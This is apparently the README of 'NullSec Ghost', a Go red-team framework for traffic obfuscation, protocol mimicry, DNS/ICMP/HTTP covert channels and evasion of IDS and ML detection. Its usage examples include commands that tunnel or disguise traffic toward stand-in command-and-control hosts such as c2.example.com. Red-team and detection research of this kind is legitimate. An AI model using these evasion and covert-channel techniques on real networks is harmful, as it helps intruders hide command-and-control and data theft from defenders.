<div align="center">

# 👻 NullSec Ghost

[![Go](https://img.shields.io/badge/Go-1.21+-00ADD8?style=for-the-badge&logo=go&logoColor=white)](https://golang.org/)
[![License](https://img.shields.io/badge/License-GPL--3.0-3fb950?style=for-the-badge)](LICENSE)
[![Version](https://img.shields.io/badge/Version-1.0.0-58a6ff?style=for-the-badge)](https://github.com/bad-antics/nullsec-ghost)

**Advanced Network Stealth & Evasion Framework**

*Traffic Obfuscation • Protocol Mimicry • Covert Channels • Anti-Detection*

</div>

---

## 🎯 Overview

NullSec Ghost is a comprehensive network stealth framework written in Go. It provides tools for traffic obfuscation, protocol mimicry, and covert channel establishment for authorized red team operations and security research.

## ⚡ Features

| Feature | Description |
|---------|-------------|
| 🌊 **Traffic Obfuscation** | Scramble, pad, and encrypt network traffic |
| 🎭 **Protocol Mimicry** | Make traffic appear as legitimate protocols |
| 📡 **Covert Channels** | DNS, ICMP, HTTP tunneling |
| 🔀 **Traffic Shaping** | Normalize patterns to avoid ML detection |
| 🛡️ **Anti-IDS** | Evade signature-based detection |
| 🌐 **Multi-Hop** | Chain proxies with protocol mixing |

## 🛠️ Components

### 1. Traffic Obfuscator
```bash
# Obfuscate outbound traffic
ghost obfuscate --mode scramble --target 10.0.0.1:443

# Pad traffic to fixed sizes
ghost obfuscate --mode padding --size 1024

# XOR encrypt with rotating key
ghost obfuscate --mode xor --key random
```

### 2. Protocol Mimicry
```bash
# Mimic HTTPS traffic
ghost mimic --protocol https --target c2.example.com

# Mimic DNS queries
ghost mimic --protocol dns --target dns.example.com

# Mimic Slack/Teams webhooks
ghost mimic --protocol webhook --platform slack
```

### 3. Covert Channels
```bash
# DNS tunneling
ghost covert dns --domain tunnel.example.com --mode bidirectional

# ICMP tunneling
ghost covert icmp --target 10.0.0.1 --payload-size 64

# HTTP covert channel
ghost covert http --url https://example.com/api --method cookies
```

### 4. Traffic Shaping
```bash
# Normalize traffic timing
ghost shape --mode timing --interval 100ms --jitter 20ms

# Mimic browser patterns
ghost shape --profile chrome --sites google.com,github.com

# Anti-ML evasion
ghost shape --mode ml-evasion --model random-forest
```

## 📦 Installation

```bash
# From source
go build -o ghost ./cmd/ghost

# Install
sudo mv ghost /usr/local/bin/
```

## 🔧 Configuration

```yaml
# ghost.yaml
obfuscation:
  enabled: true
  mode: scramble
  padding: true
  pad_size: 1024
  
mimicry:
  protocol: https
  user_agent: "Mozilla/5.0..."
  tls_fingerprint: chrome
  
covert:
  channel: dns
  domain: tunnel.example.com
  encoding: base32
  
shaping:
  timing:
    interval: 100ms
    jitter: 20%
  burst_size: 5
  profile: browser
```

## 🎭 Evasion Modes

### Passive Mode
Observe and adapt to network patterns without generating suspicious traffic.

### Active Mode
Actively obfuscate and disguise all outbound communications.

### Chameleon Mode
Dynamically switch protocols and patterns based on network environment.

```bash
# Chameleon mode - auto-adapt
ghost --mode chameleon --target c2.example.com
```

## 🔬 Research Applications

- Network detection system testing
- IDS/IPS evasion research
- Traffic analysis countermeasures
- Red team C2 infrastructure
- Covert communication research

---

<div align="center">

**[bad-antics](https://github.com/bad-antics)** • Part of [NullSec Linux](https://github.com/bad-antics/nullsec-linux)

</div>
